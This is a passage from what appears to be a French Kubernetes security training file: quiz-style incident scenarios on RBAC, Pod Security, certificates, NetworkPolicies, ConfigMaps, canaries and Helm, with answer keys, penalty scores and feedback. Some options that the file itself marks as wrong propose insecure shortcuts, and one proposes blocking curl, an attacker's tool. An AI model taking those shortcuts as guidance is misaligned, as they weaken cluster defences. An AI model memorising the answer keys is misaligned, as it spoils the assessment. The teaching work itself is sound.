    { txt: "Le SBOM de l'image montre une bibliothèque de lecture XML en version 2.1. Une CVE critique (exécution de code) a été publiée hier.",
      q: "Que corriger durablement ?",
      ch: [
        { t: "Mettre à jour la dépendance, reconstruire, scanner et signer l'image en CI, déployer par digest via Git. Puis faire tourner les secrets que le Pod pouvait lire.", ok: true, m: 5,
          fb: "On ferme la faille par la chaîne normale (la seule qui produit une image signée acceptée en prod). Et on considère que tout ce que le Pod voyait est compromis." },
        { t: "Ajouter une règle Falco qui bloque `curl`.", m: 8, fb: "Falco détecte et alerte ; il ne bloque pas. Et l'attaquant a d'autres outils que curl." },
        { t: "Passer le Pod en `privileged` pour mieux le surveiller.", m: 15, fb: "On donnerait à l'attaquant l'accès au node. C'est l'inverse de ce qu'il faut faire." },
        { t: "Ajouter la CVE à la liste des exceptions du scanner, puisque l'attaque a été bloquée.", m: 15, fb: "L'attaque suivante utilisera peut-être une sortie autorisée (postgres, redis). La faille doit être corrigée." }
      ] }
  ],
  fin: { txt: "À 5 h 30, la version corrigée est en prod. Le post-mortem d'Inès est court : « Détecté par Falco en 1 minute, propagation bloquée par la NetworkPolicy, Pod confiné sans coupure. La couche qui a manqué : la veille des dépendances. »",
    lecons: ["Falco détecte à l'exécution (appels système) ; il ne bloque pas par défaut.",
      "Le journal d'audit permet de distinguer un geste humain via l'API (`exec`, `debug`) d'une exécution venant de l'application.",
      "Confiner avant de supprimer : retirer le Pod du Service, l'isoler par NetworkPolicy, garder les preuves.",
      "Une NetworkPolicy d'egress stricte peut bloquer la suite d'une attaque (téléchargement, exfiltration)."] }
},

/* ------------------------------------------------------------------ */
{ id: "psa-refus", cert: "kcsa",
  titre: "La version qui n'arrive jamais",
  accroche: "Argo CD dit « Synced ». Pourtant la version 1.5 de `cuisine` n'a aucun Pod. Et aucune erreur visible.",
  decor: "Mardi, 15 h. Malik a réécrit le Deployment de `cuisine` pour la version 1.5, à partir d'un exemple trouvé sur Internet. Fusionné, synchronisé… mais les cuisiniers ne voient pas le nouvel écran.",
  refs: ["kcsa/03-kubernetes-security-fundamentals/05-pod-security-admissions/01-pod-security-admission", "kcsa/03-kubernetes-security-fundamentals/04-pod-security-standards/01-les-trois-profils", "kcsa/01-overview-of-cloud-native-security/06-workload-and-application-code-security/02-securitycontext"],
  etapes: [
    { ev: [{ c: `$ kubectl get deploy cuisine
NAME      READY   UP-TO-DATE   AVAILABLE   AGE
cuisine   2/2     0            2           40d
$ kubectl get rs -l app=cuisine
NAME                 DESIRED   CURRENT   READY   AGE
cuisine-5f6d7c8b9    2         2         2       12d
cuisine-7d9e8f1a2    1         0         0       9m` }],
      q: "Le nouveau ReplicaSet veut 1 Pod, mais n'en a aucun. Où est l'erreur ?",
      ch: [
        { t: "Dans les événements du nouveau ReplicaSet : `kubectl describe rs cuisine-7d9e8f1a2`.", ok: true, m: 2,
          ev: [{ c: `Events:
  Warning  FailedCreate  replicaset-controller  Error creating: pods "cuisine-7d9e8f1a2-" is forbidden:
  violates PodSecurity "restricted:latest": allowPrivilegeEscalation != false (container "cuisine"
  must set securityContext.allowPrivilegeEscalation=false), unrestricted capabilities (container
  "cuisine" must set securityContext.capabilities.drop=["ALL"]), runAsNonRoot != true (pod or
  container "cuisine" must set securityContext.runAsNonRoot=true), seccompProfile (pod or container
  "cuisine" must set securityContext.seccompProfile.type to "RuntimeDefault" or "Localhost")` }],
          fb: "C'est le ReplicaSet qui crée les Pods, donc c'est lui qui reçoit le refus. Le message de Pod Security Admission liste chaque règle violée." },
        { t: "`kubectl logs deploy/cuisine`", m: 6, fb: "Les logs montreraient ceux d'un ancien Pod (version 1.4). Le nouveau Pod n'a jamais existé." },
        { t: "Dans les alertes Falco.", m: 6, fb: "Falco surveille ce qui s'exécute. Ici, rien ne s'est exécuté : le Pod a été refusé avant." },
        { t: "`kubectl get nodes`", m: 6, fb: "CURRENT vaut 0 : le Pod n'a pas été créé du tout, ce n'est donc pas un problème de placement." }
      ] },
    { txt: "Sofia ouvre le diff de la merge request.",
      ev: [{ c: `-      securityContext:
-        runAsNonRoot: true
-        seccompProfile: { type: RuntimeDefault }
       containers:
       - name: cuisine
-        image: registry.cloudpizza.fr/cuisine@sha256:e02b3f41...
+        image: registry.cloudpizza.fr/cuisine@sha256:51aa09c7...
...
-        securityContext:
-          allowPrivilegeEscalation: false
-          readOnlyRootFilesystem: true
-          capabilities: { drop: ["ALL"] }`, l: "txt" }],
      q: "Pourquoi Argo CD affichait-il « Synced » sans erreur ?",
      ch: [
        { t: "Le mode `enforce` de PSA s'applique aux **Pods**, pas aux Deployments : le Deployment a été accepté, c'est la création des Pods par le contrôleur qui a échoué.", ok: true, m: 2,
          fb: "Exactement. Les modes `warn` et `audit` vérifient aussi les Deployments. Mais l'avertissement `warn` est renvoyé au client qui applique le manifeste (ici Argo CD), et personne ne l'a vu." },
        { t: "Argo CD contourne les contrôleurs d'admission.", m: 8, fb: "Argo CD passe par l'API server comme tout le monde : l'admission s'applique à ses requêtes." },
        { t: "Le namespace a perdu son label `enforce`.", m: 6, fb: "Le refus cite bien `restricted:latest` : le label est en place et fonctionne." },
        { t: "L'image n'est pas signée.", m: 6, fb: "Une image non signée serait refusée par le webhook de vérification de signature, avec un autre message. Ici, c'est Pod Security." }
      ] },
    { q: "Comment corriger, et éviter que ça se reproduise ?",
      ch: [
        { t: "Remettre le `securityContext` dans Git, et ajouter en CI une vérification des manifestes (`kubectl apply --dry-run=server` ou un validateur de politiques) avant la fusion.", ok: true, m: 5,
          fb: "La 1.5 démarre. Et la prochaine erreur de ce type sera bloquée dans la merge request, avant d'atteindre le cluster." },
        { t: "Passer le namespace en `baseline` le temps de la mise en prod.", m: 15, fb: "On baisse la protection de tous les services pour l'erreur d'un seul. Et « temporaire » dure souvent longtemps." },
        { t: "Ajouter une exemption PSA pour l'utilisateur de Malik.", m: 10, fb: "Inutile en plus d'être dangereux : ce n'est pas Malik qui crée les Pods, c'est le contrôleur des ReplicaSets." },
        { t: "Mettre `privileged: true` pour que le Pod passe partout.", m: 20, fb: "Un Pod privilégié est justement ce que `restricted` doit empêcher. Il serait refusé, et heureusement." }
      ] }
  ],
  fin: { txt: "La 1.5 est en prod à 15 h 25. Malik garde un modèle de Deployment « conforme restricted » dans le dépôt, pour ne plus partir d'un exemple trouvé sur Internet.",
    lecons: ["`enforce` refuse les Pods, pas les Deployments : un Deployment accepté peut n'avoir aucun Pod.",
      "Les erreurs de création de Pods sont dans les événements du **ReplicaSet** (`FailedCreate`).",
      "`warn` et `audit` vérifient aussi les ressources de workload : lire les avertissements !",
      "Vérifier les manifestes en CI attrape ces erreurs avant le cluster."] }
},

/* ------------------------------------------------------------------ */
{ id: "rbac-trop-large", cert: "kcsa",
  titre: "Le droit que tout le monde avait",
  accroche: "Le rapport de pentest tombe : « Depuis n'importe quel Pod, nous avons lu les Secrets ». Pourtant, le RBAC a été revu.",
  decor: "Lundi. Un cabinet externe a testé le cluster. Une ligne du rapport fait pâlir Sofia : « Depuis un Pod du namespace `recette`, nous avons pu lire tous les Secrets de `cloudpizza` ». Inès mène l'enquête.",
  refs: ["kcsa/03-kubernetes-security-fundamentals/02-authorization/02-rbac-moindre-privilege", "kcsa/03-kubernetes-security-fundamentals/01-authentication/02-serviceaccounts-et-tokens", "kcsa/03-kubernetes-security-fundamentals/08-audit-logging/01-politique-d-audit", "kcsa/04-kubernetes-threat-model/06-access-to-sensitive-data/01-donnees-sensibles"],
  etapes: [
    { q: "Comment vérifier ce qu'un ServiceAccount de `recette` a le droit de faire dans `cloudpizza` ?",
      ch: [
        { t: "`kubectl auth can-i --list --as=system:serviceaccount:recette:default -n cloudpizza`", ok: true, m: 2,
          ev: [{ c: `Resources          Non-Resource URLs   Resource Names   Verbs
secrets            []                  []               [get list watch]
selfsubjectreviews.authentication.k8s.io   []           []               [create]
...` }],
          fb: "L'usurpation d'identité (`--as`) permet de tester les droits réels d'un compte. Le ServiceAccount **default** de `recette` lit les Secrets de la prod !" },
        { t: "`kubectl get sa -n recette`", m: 6, fb: "La liste des ServiceAccounts ne dit rien de leurs droits : les droits viennent des bindings." },
        { t: "Relire le Role `livraison`.", m: 6, fb: "Il a été corrigé après l'incident, et il ne concerne qu'un seul ServiceAccount. Le rapport parle de n'importe quel Pod." },
        { t: "`kubectl describe secret -n cloudpizza`", m: 6, fb: "Ça montre les Secrets, pas qui peut les lire. RBAC est stocké dans les Roles et les bindings." }
      ] },
    { ev: [{ c: `$ kubectl get clusterrolebindings -o wide | grep -i serviceaccounts
outil-sauvegarde   ClusterRole/lecteur-secrets   45d   Group/system:serviceaccounts
$ kubectl get clusterrole lecteur-secrets -o jsonpath='{.rules}'
[{"apiGroups":[""],"resources":["secrets"],"verbs":["get","list","watch"]}]` }],
      txt: "Inès cherche d'où vient ce droit.",
      q: "Que signifie ce binding ?",
      ch: [
        { t: "Il donne le droit de lire les Secrets de tout le cluster à **tous** les ServiceAccounts de **tous** les namespaces (le groupe `system:serviceaccounts`).", ok: true, m: 2,
          fb: "Exactement. Lors de l'installation de l'outil de sauvegarde, quelqu'un a lié le ClusterRole au groupe de tous les ServiceAccounts au lieu du seul ServiceAccount de l'outil." },
        { t: "Il ne concerne que le ServiceAccount `default` de chaque namespace.", m: 6, fb: "Le groupe `system:serviceaccounts` contient tous les ServiceAccounts. `system:serviceaccounts:<ns>` ne contient que ceux d'un namespace." },
        { t: "Il ne s'applique qu'au namespace de l'outil de sauvegarde.", m: 6, fb: "Un ClusterRoleBinding donne les droits sur **tout** le cluster. Pour un seul namespace, il faut un RoleBinding." },
        { t: "Il ne concerne que les administrateurs du cluster.", m: 6, fb: "Les administrateurs sont des utilisateurs ou des groupes humains. Ici, ce sont les comptes des Pods." }
      ] },
    { q: "Quel plan d'action proposes-tu ?",
      ch: [
        { t: "Lier le ClusterRole au seul ServiceAccount de l'outil, supprimer l'ancien binding, chercher dans l'audit qui a lu des Secrets depuis 45 jours, puis faire tourner ceux qui ont pu fuiter.", ok: true, m: 6,
          fb: "On corrige la cause, puis on mesure l'impact grâce à l'audit (niveau Metadata sur les Secrets : qui, quand, lequel). Et on change ce qui a pu fuiter." },
        { t: "Supprimer tous les Secrets du cluster.", m: 25, fb: "Toutes les applications s'arrêtent, et le binding fautif est toujours là." },
        { t: "Mettre `automountServiceAccountToken: false` partout et s'arrêter là.", m: 10, fb: "Utile en défense en profondeur, mais tout Pod qui monte un jeton (et l'outil lui-même) garde le droit. La cause reste en place." },
        { t: "Désactiver RBAC et revenir au mode ABAC.", m: 20, fb: "ABAC est plus difficile à gérer et à auditer. Le problème est un mauvais binding, pas RBAC." }
      ] }
  ],
  fin: { txt: "L'audit montre une seule lecture suspecte : celle du cabinet de pentest. Inès ajoute une vérification automatique : aucun binding vers `system:serviceaccounts`, `system:authenticated` ou `system:anonymous` n'est accepté sans relecture.",
    lecons: ["`kubectl auth can-i --list --as=…` révèle les droits réels d'un compte, quelle que soit leur origine.",
      "Groupes à surveiller dans les bindings : `system:serviceaccounts`, `system:authenticated`, `system:unauthenticated`.",
      "ClusterRoleBinding = tout le cluster ; RoleBinding = un namespace (même s'il référence un ClusterRole).",
      "Après une fuite possible : corriger, mesurer avec l'audit, faire tourner les secrets."] }
},

/* ------------------------------------------------------------------ */
{ id: "certificats-expires", cert: "kcsa",
  titre: "Le lundi où plus rien ne répondait",
  accroche: "`kubectl` refuse de parler au cluster de la franchise de Lyon : « certificate has expired ». Le cluster a un an et un jour.",
  decor: "Lundi, 8 h. La franchise de Lyon a son propre petit cluster, monté avec kubeadm l'an dernier par un prestataire. Ce matin, Jade ne peut plus rien faire.",
  refs: ["kcsa/05-platform-security/04-pki/02-cycle-de-vie-des-certificats", "kcsa/05-platform-security/04-pki/01-les-autorites-du-cluster", "kcsa/02-kubernetes-cluster-component-security/01-api-server/01-durcir-l-api-server"],
  etapes: [
    { ev: [{ c: `$ kubectl get pods -A
Unable to connect to the server: tls: failed to verify certificate: x509: certificate has expired
or is not yet valid: current time 2026-11-20T08:02:11Z is after 2026-11-19T07:58:40Z` }],
      q: "Quelle est la première vérification ?",
      ch: [
        { t: "Sur un node du control plane : `kubeadm certs check-expiration`.", ok: true, m: 3,
          ev: [{ c: `CERTIFICATE                EXPIRES                  RESIDUAL TIME   CERTIFICATE AUTHORITY
admin.conf                 Nov 19, 2026 07:58 UTC   <invalid>       ca
apiserver                  Nov 19, 2026 07:58 UTC   <invalid>       ca
apiserver-etcd-client      Nov 19, 2026 07:58 UTC   <invalid>       etcd-ca
apiserver-kubelet-client   Nov 19, 2026 07:58 UTC   <invalid>       ca
controller-manager.conf    Nov 19, 2026 07:58 UTC   <invalid>       ca
scheduler.conf             Nov 19, 2026 07:58 UTC   <invalid>       ca
...
CERTIFICATE AUTHORITY   EXPIRES                  RESIDUAL TIME
ca                      Nov 17, 2035 07:58 UTC   9y
etcd-ca                 Nov 17, 2035 07:58 UTC   9y
front-proxy-ca          Nov 17, 2035 07:58 UTC   9y` }],
          fb: "Le tableau est clair : tous les certificats feuilles ont expiré hier, les autorités de certification sont valides jusqu'en 2035." },
        { t: "Reculer l'horloge du poste de Jade d'une semaine.", m: 10, fb: "Le serveur et les composants vérifient aussi les dates. Et fausser les horloges casse bien d'autres choses (jetons, journaux)." },
        { t: "Relancer avec `kubectl --insecure-skip-tls-verify`.", m: 10, fb: "On ignore la vérification du certificat du serveur, mais le certificat **client** de Jade a aussi expiré : l'authentification échoue. Et c'est une mauvaise habitude." },
        { t: "Réinstaller le cluster.", m: 30, fb: "Rien n'est perdu : les CA sont valides, on peut renouveler les certificats sans tout reconstruire." }
      ] },
    { q: "Que signifie ce tableau ?",
      ch: [
        { t: "Les certificats signés par kubeadm durent 1 an ; les CA durent 10 ans. Elles sont valides, donc on peut signer de nouveaux certificats sans tout refaire.", ok: true, m: 2,
          fb: "C'est le cas le plus fréquent sur un cluster kubeadm jamais mis à jour : `kubeadm upgrade` renouvelle les certificats, et personne n'en a fait en un an." },
        { t: "La CA a expiré, il faut recréer toute la PKI.", m: 8, fb: "Les CA expirent en 2035 : elles sont valides." },
        { t: "Un attaquant a révoqué les certificats.", m: 8, fb: "Kubernetes ne gère pas de liste de révocation pour ses certificats clients : c'est d'ailleurs une de leurs faiblesses. Ici, c'est une simple expiration." },
        { t: "etcd est corrompu.", m: 8, fb: "Rien ne l'indique : le message est une erreur de validité de certificat." }
      ] },
    { q: "Quelle procédure suis-tu ?",
      ch: [
        { t: "`kubeadm certs renew all`, puis redémarrer les static Pods du control plane (apiserver, controller-manager, scheduler, etcd), puis récupérer le nouveau `admin.conf`.", ok: true, m: 8,
          fb: "Les composants lisent leurs certificats au démarrage : sans redémarrage, ils gardent les anciens en mémoire. Le nouveau `admin.conf` contient le nouveau certificat client." },
        { t: "`kubeadm certs renew all`, et c'est tout.", m: 10, fb: "Les fichiers sont neufs, mais l'API server utilise toujours l'ancien certificat chargé en mémoire. Il faut redémarrer les composants." },
        { t: "Supprimer `/etc/kubernetes/pki` et relancer `kubeadm init`.", m: 30, fb: "On détruit les CA : tous les kubelets, tous les kubeconfigs, tous les jetons deviennent invalides. C'est une reconstruction complète." },
        { t: "Copier les certificats du cluster de prod.", m: 25, fb: "Ils sont signés par une autre CA, que ce cluster ne connaît pas. Et on mélange les identités de deux clusters." }
      ] }
  ],
  fin: { txt: "À 8 h 45, le cluster de Lyon répond. Les kubelets n'ont rien eu : leur certificat client se renouvelle automatiquement. Jade ajoute une alerte 30 jours avant chaque expiration et planifie une mise à jour du cluster tous les trimestres.",
    lecons: ["kubeadm : certificats feuilles valides 1 an, CA valides 10 ans.",
      "`kubeadm certs check-expiration` puis `kubeadm certs renew` ; redémarrer ensuite les composants du control plane.",
      "Mettre à jour le cluster régulièrement renouvelle aussi les certificats.",
      "Un certificat client ne peut pas être révoqué : préférer des durées courtes et une rotation automatique."] }
},

/* ------------------------------------------------------------------ */
{ id: "netpol-dns", cert: "kcsa",
  titre: "Le paiement coupé du monde",
  accroche: "Inès active le default-deny en recette. Trente secondes plus tard, le paiement ne joint plus la banque.",
  decor: "Mercredi, 14 h. Inès déploie les NetworkPolicies en recette, en commençant par `default-deny` (Ingress et Egress). Les tests automatiques du paiement échouent aussitôt.",
  refs: ["kcsa/03-kubernetes-security-fundamentals/07-network-policy/01-default-deny-ingress-egress", "kcsa/03-kubernetes-security-fundamentals/07-network-policy/02-selecteurs-et-pieges", "kcna/02-container-orchestration/01-networking/03-dns"],
  etapes: [
    { ev: [{ c: `$ kubectl logs -n recette deploy/paiement | tail -1
ERROR dial tcp: lookup api.banque.example on 10.96.0.10:53: read udp 10.244.2.17:41234->10.96.0.10:53: i/o timeout` }],
      q: "Qu'est-ce qui est bloqué ?",
      ch: [
        { t: "La résolution DNS : le Pod n'obtient pas de réponse de CoreDNS (10.96.0.10:53). Le default-deny Egress bloque aussi le DNS.", ok: true, m: 2,
          fb: "Oui : « lookup … i/o timeout ». Le Pod n'a même pas réussi à traduire le nom de la banque en adresse IP." },
        { t: "L'API de la banque est en panne.", m: 6, fb: "On n'est pas encore allé jusqu'à la banque : l'échec a lieu pendant le `lookup` (DNS), vers une IP du cluster." },
        { t: "Le certificat de la banque a expiré.", m: 6, fb: "Une erreur TLS arriverait après la connexion. Ici, on n'a pas même l'adresse IP." },
        { t: "Le Service `paiement` a un mauvais selector.", m: 6, fb: "C'est une connexion **sortante** de paiement qui échoue, pas une connexion vers lui." }
      ] },
    { q: "Quelle règle d'egress ajoutes-tu pour le DNS ?",
      ch: [
        { t: "Vers les Pods `k8s-app: kube-dns` du namespace `kube-system`, en UDP **et** TCP 53.", ok: true, m: 3,
          ev: [{ c: `egress:
- to:
  - namespaceSelector:
      matchLabels: { kubernetes.io/metadata.name: kube-system }
    podSelector:
      matchLabels: { k8s-app: kube-dns }
  ports:
  - { protocol: UDP, port: 53 }
  - { protocol: TCP, port: 53 }`, l: "yaml" }],
          fb: "Le namespaceSelector et le podSelector sont dans le **même** élément : « les Pods kube-dns DU namespace kube-system ». Et TCP sert aux réponses trop grandes pour UDP." },
        { t: "Vers `ipBlock: 10.96.0.10/32` (l'IP du Service DNS), port 53.", m: 8, fb: "Piège classique : la NetworkPolicy est appliquée après la traduction de l'IP du Service vers l'IP d'un Pod CoreDNS. Il faut viser les Pods, pas l'IP du Service." },
        { t: "Vers les Pods `kube-dns`, en UDP 53 seulement.", m: 5, fb: "Ça marche la plupart du temps, mais les réponses volumineuses repassent en TCP et échoueront de façon aléatoire." },
        { t: "Autoriser toute la sortie pour `paiement`.", m: 12, fb: "On annule le default-deny pour le service le plus sensible. Un Pod compromis pourrait joindre n'importe quelle adresse." }
      ] },
    { txt: "Le DNS fonctionne. Inès applique la règle `paiement-sortie` (banque en 203.0.113.0/24, port 443). Nouvelle erreur.",
      ev: [{ c: `$ kubectl logs -n recette deploy/paiement | tail -1
ERROR dial tcp 198.51.100.20:443: i/o timeout
$ dig +short api.banque.example
198.51.100.20` }],
      q: "Que se passe-t-il, et que fais-tu ?",
      ch: [
        { t: "La banque a changé d'hébergeur : son IP n'est plus dans l'`ipBlock`. Les NetworkPolicies ne connaissent que des IP : mettre à jour les plages publiées par la banque, ou utiliser un CNI qui gère des règles par nom de domaine (FQDN) ou un proxy de sortie.", ok: true, m: 5,
          fb: "C'est la limite de l'`ipBlock` : rigide face à des IP qui changent. Cilium et Calico proposent des politiques par nom de domaine, au-delà de l'API standard." },
        { t: "Ajouter `0.0.0.0/0` sur le port 443.", m: 12, fb: "Tout Internet en HTTPS devient joignable, y compris le serveur d'un attaquant. On perd l'intérêt de la règle." },
        { t: "Écrire `ipBlock: { cidr: api.banque.example }`.", m: 8, fb: "Le champ `cidr` n'accepte que des plages d'adresses IP. L'API NetworkPolicy standard ne connaît pas les noms de domaine." },
        { t: "Supprimer le default-deny : il cause trop de problèmes.", m: 15, fb: "On revient au réseau plat qui a permis l'étape ⑥ de l'attaque. Les problèmes se règlent un par un." }
      ] }
  ],
  fin: { txt: "En fin d'après-midi, toutes les politiques passent en recette. Inès écrit une checklist : « 1. DNS d'abord. 2. Chaque flux autorisé deux fois (sortie de l'un, entrée de l'autre). 3. Tester en recette avant la prod. »",
    lecons: ["Un default-deny Egress bloque aussi le DNS : c'est la première règle à ajouter.",
      "Viser les Pods CoreDNS (namespaceSelector + podSelector dans le même élément), pas l'IP du Service.",
      "DNS = UDP **et** TCP 53.",
      "`ipBlock` n'accepte que des IP : pour des noms de domaine, il faut un CNI avancé ou un proxy de sortie."] }
},

/* =================================================================== CKAD */
{ id: "configmap-ignore", cert: "ckad",
  titre: "Le taux qui ne change pas",
  accroche: "Le marketing passe le taux de points à 12. Une heure plus tard, les clients gagnent toujours 10 points par euro.",
  decor: "Mardi, 10 h. Pour une opération spéciale, Bruno veut 12 points par euro au lieu de 10. Nora fait `kubectl edit configmap fidelite-config-…` et met `TAUX: \"12\"`. À 11 h, Bruno appelle : « Rien n'a changé ! »",
  refs: ["ckad/04-application-environment-configuration-and-security/04-configmaps/02-consommer-des-configmaps", "ckad/02-application-deployment/04-kustomize/02-patches-et-generateurs", "kcna/03-cloud-native-application-delivery/01-application-delivery/02-gitops"],
  etapes: [
    { q: "Quelle est la première vérification ?",
      ch: [
        { t: "Regarder la valeur que voit vraiment un Pod : `kubectl exec deploy/fidelite -n fidelite -- printenv TAUX`.", ok: true, m: 2,
          ev: [{ c: `$ kubectl exec deploy/fidelite -n fidelite -- printenv TAUX
10
$ kubectl get cm -n fidelite | grep fidelite-config
fidelite-config-7h2k9m4c5t   4      3d` }],
          fb: "Le Pod voit toujours 10. Et le ConfigMap a un nom suffixé : il a été généré par Kustomize." },
        { t: "Supprimer tous les Pods pour qu'ils relisent la configuration.", m: 8, fb: "Peut-être une partie de la solution, mais sans comprendre : et si le ConfigMap lui-même était revenu à 10 ?" },
        { t: "Vérifier les logs du contrôleur de ConfigMaps.", m: 6, fb: "Il n'existe pas de contrôleur qui « applique » les ConfigMaps aux Pods." },
        { t: "Augmenter le nombre de réplicas.", m: 6, fb: "Les nouveaux Pods liraient la valeur actuelle du ConfigMap, mais les anciens resteraient à 10. On n'a toujours pas vérifié ce qui est stocké." }
      ] },
    { txt: "Nora relit le ConfigMap.",
      ev: [{ c: `$ kubectl get cm fidelite-config-7h2k9m4c5t -n fidelite -o jsonpath='{.data.TAUX}'
10
$ kubectl get events -n argocd --field-selector involvedObject.name=fidelite-prod | tail -1
Normal  OperationCompleted  Sync operation to 4e8b21f succeeded (self-heal)` }],
      q: "Pourquoi le ConfigMap affiche-t-il de nouveau 10 ?",
      ch: [
        { t: "Argo CD (selfHeal) a remis le ConfigMap tel qu'il est décrit dans Git : la modification à la main a été annulée.", ok: true, m: 2,
          fb: "En GitOps, `kubectl edit` est un écart (drift). La source de vérité est le `configMapGenerator` de `apps/fidelite/kustomization.yaml`." },
        { t: "Un ConfigMap ne peut pas être modifié une fois créé.", m: 6, fb: "C'est seulement vrai avec `immutable: true`, qui n'est pas utilisé ici." },
        { t: "La valeur doit être un nombre, pas une chaîne.", m: 6, fb: "C'est l'inverse : les valeurs d'un ConfigMap sont des chaînes." },
        { t: "Le kubelet a réécrit le ConfigMap.", m: 6, fb: "Le kubelet lit les ConfigMaps, il ne les modifie pas." }
      ] },
    { q: "Quelle est la bonne correction ?",
      ch: [
        { t: "Changer `TAUX=12` dans le `configMapGenerator` du dépôt et fusionner : le nom du ConfigMap change, donc le Deployment change, donc les Pods sont relancés.", ok: true, m: 5,
          fb: "Le suffixe de hachage transforme un changement de configuration en rollout. Les variables d'environnement, lues au démarrage, prennent la nouvelle valeur." },
        { t: "Refaire `kubectl edit`, puis `kubectl rollout restart`.", m: 10, fb: "Argo CD annulera à nouveau la modification, et les Pods relancés liront… 10." },
        { t: "Désactiver le selfHeal d'Argo CD pour la journée.", m: 12, fb: "On casse la garantie du GitOps pour éviter une merge request de deux minutes." },
        { t: "Monter le ConfigMap en volume au lieu de variables.", m: 8, fb: "Les fichiers se mettent à jour à chaud, mais le ConfigMap serait toujours ramené à 10 par Argo CD. Et le code lit une variable." }
      ] }
  ],
  fin: { txt: "La merge request est fusionnée à 11 h 20. Argo CD crée `fidelite-config-9d4f…`, le Deployment fait son rolling update, et les clients gagnent 12 points par euro à 11 h 23.",
    lecons: ["Toujours vérifier ce que voit le Pod (`exec … printenv`), pas seulement ce qu'on croit avoir changé.", "Une variable d'environnement est lue au démarrage du conteneur.", "En GitOps, une modification à la main est annulée : on change Git.", "Le `configMapGenerator` de Kustomize relance les Pods automatiquement quand la configuration change."] }
},

{ id: "canary-muet", cert: "ckad",
  titre: "Le canary muet",
  accroche: "La 2.0 de `fidelite` est déployée en canary depuis une heure. Les logs du canary sont vides. Aucun client ne l'a jamais atteinte.",
  decor: "Mercredi. Malik a déployé le Deployment `fidelite-canary` (1 Pod, image 2.0) à côté des 9 Pods stables, pour tester le nouveau calcul sur 10 % des clients.",
  refs: ["ckad/02-application-deployment/01-deployment-strategies/02-canary", "ckad/05-services-and-networking/02-services/02-dns-et-endpoints", "ckad/01-application-design-and-build/02-workload-resources/02-deployment-au-clavier"],
  etapes: [
    { ev: [{ c: `$ kubectl logs deploy/fidelite-canary -n fidelite --since=1h | grep -c "POST /points"
0
$ kubectl get endpointslices -l kubernetes.io/service-name=fidelite -n fidelite -o jsonpath='{.items[*].endpoints[*].addresses[*]}' | wc -w
9` }],
      q: "Le Service a 9 adresses. Que conclus-tu ?",
      ch: [
        { t: "Le Pod canary n'est pas sélectionné par le Service : il faut comparer le selector du Service et les labels du Pod canary.", ok: true, m: 2,
          ev: [{ c: `$ kubectl get svc fidelite -n fidelite -o jsonpath='{.spec.selector}'
{"app":"fidelite"}
$ kubectl get pods -n fidelite -l 'app in (fidelite,fidelite-canary)' -L app,track | tail -2
fidelite-6c…-x8b3r          1/1   Running   app=fidelite          track=stable
fidelite-canary-5d…-k2x9p   1/1   Running   app=fidelite-canary   track=` }],
          fb: "Le Pod canary porte `app=fidelite-canary` : c'est le label par défaut de `kubectl create deployment fidelite-canary`." },
        { t: "Le Pod canary n'est pas prêt.", m: 6, fb: "Même non prêt, il apparaîtrait dans la slice (marqué non prêt). Et il est 1/1 Running." },
        { t: "Le canary reçoit 10 % du trafic, c'est juste qu'il n'y a pas eu de commande.", m: 6, fb: "9 adresses pour 10 Pods : le compte n'y est pas." },
        { t: "Le DNS ne connaît pas le canary.", m: 6, fb: "Le DNS donne l'IP du Service ; ce sont les EndpointSlices qui listent les Pods." }
      ] },
    { txt: "Nora tente de corriger avec `kubectl edit deploy fidelite-canary` : elle remplace `app: fidelite-canary` par `app: fidelite` partout.",
      ev: [{ c: `error: deployments.apps "fidelite-canary" is invalid: spec.selector: Invalid value:
v1.LabelSelector{MatchLabels:map[string]string{"app":"fidelite"}, …}: field is immutable` }],
      q: "Que se passe-t-il ?",
      ch: [
        { t: "Le selector d'un Deployment est immuable : il faut supprimer et recréer le Deployment canary avec le bon selector.", ok: true, m: 3,
          fb: "On en profite pour bien faire : selector `app: fidelite, track: canary`, et les mêmes labels dans le template." },
        { t: "Il faut ajouter `--force` à `kubectl edit`.", m: 6, fb: "`edit` n'a pas cette option ; et rien ne contourne l'immuabilité du selector, sauf recréer l'objet." },
        { t: "Il faut changer le selector du Service à la place.", m: 8, fb: "Le Service sélectionnerait alors seulement le canary : 100 % du trafic sur la 2.0." },
        { t: "Il faut éditer les Pods directement.", m: 8, fb: "Changer le label d'un Pod le ferait sortir de son ReplicaSet, qui en recréerait un autre… sans le label." }
      ] },
    { q: "Quel selector et quels labels donnes-tu au nouveau `fidelite-canary` ?",
      ch: [
        { t: "Selector `app: fidelite, track: canary` ; labels du template `app: fidelite, track: canary`.", ok: true, m: 3,
          fb: "Le label commun `app: fidelite` donne le trafic, le label `track: canary` distingue le Deployment du stable (`track: stable`)." },
        { t: "Selector `app: fidelite` ; labels `app: fidelite`.", m: 10, fb: "Le selector chevaucherait celui du stable : deux Deployments revendiqueraient les mêmes Pods, comportement non défini." },
        { t: "Selector `track: canary` ; labels `track: canary`.", m: 6, fb: "Le Service (`app: fidelite`) ne le sélectionnerait toujours pas." },
        { t: "Aucun selector : Kubernetes le déduit.", m: 6, fb: "En `apps/v1`, le selector est obligatoire." }
      ] }
  ],
  fin: { txt: "Le nouveau canary est créé à 14 h 05. Dix minutes plus tard, environ un appel sur dix arrive sur la 2.0, et le nouveau calcul de points est validé le lendemain.",
    lecons: ["`kubectl create deployment x` pose le label `app=x` : à adapter pour un canary.", "Un canary natif = un label commun (Service) + un label distinct (selector du Deployment).", "Le selector d'un Deployment est immuable : on recrée le Deployment.", "Compter les adresses de l'EndpointSlice dit tout de suite si un Pod reçoit du trafic."] }
},

{ id: "helm-valeurs-perdues", cert: "ckad",
  titre: "La mise à jour qui oublie Lyon",
  accroche: "Jade met à jour la release Helm de la franchise de Lyon vers le chart 1.5.0. Échec : « franchise est obligatoire ».",
  decor: "Jeudi, 9 h. La franchise de Lyon a installé `fidelite` le mois dernier avec `--set franchise=lyon --set replicaCount=2`. Jade lance la mise à jour du chart.",
  refs: ["ckad/02-application-deployment/03-helm/03-mettre-a-jour-et-revenir", "ckad/02-application-deployment/03-helm/02-installer-et-configurer"],
  etapes: [
    { ev: [{ c: `$ helm upgrade fidelite-lyon cloudpizza/fidelite --version 1.5.0 -n lyon
Error: UPGRADE FAILED: execution error at (fidelite/templates/deployment.yaml:7:16): franchise est obligatoire` }],
      q: "Que s'est-il passé ?",
      ch: [
        { t: "Sans `-f`, `--set` ni `--reuse-values`, l'upgrade repart des valeurs par défaut du chart : `franchise` est vide, et le chart l'exige.", ok: true, m: 2,
          fb: "Les valeurs fournies à l'installation ne sont pas reprises automatiquement par `helm upgrade`." },
